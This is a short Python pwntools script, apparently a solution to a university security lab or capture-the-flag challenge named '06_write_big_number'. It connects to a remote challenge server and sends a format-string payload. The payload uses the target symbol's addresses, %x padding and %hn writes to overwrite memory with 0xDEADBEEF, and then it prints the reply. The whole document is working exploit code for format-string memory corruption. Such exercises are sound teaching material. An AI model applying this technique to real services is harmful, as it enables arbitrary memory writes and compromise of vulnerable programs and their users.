from urllib import response
from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25196

s = remote(SERVER, PORT, timeout=9999)

elf = ELF("06_write_big_number")
target_address = elf.symbols["target"]

payload = p32(target_address) # lower 2 bytes
payload += p32(target_address + 2) # higher 2 bytes
payload += b"%48871x" # 48871 = 0xBEEF - 8 (length of the payload so far)
payload += b"%7$hn" # write lower 2 bytes
payload += b"%8126x" # 8126 = 0xDEAD - 0xBEEF
payload += b"%8$hn" # write higher 2 bytes

s.sendline(payload)

s.recvline() # skip prints
s.recvline()

r = s.recvline() 
print(r.decode())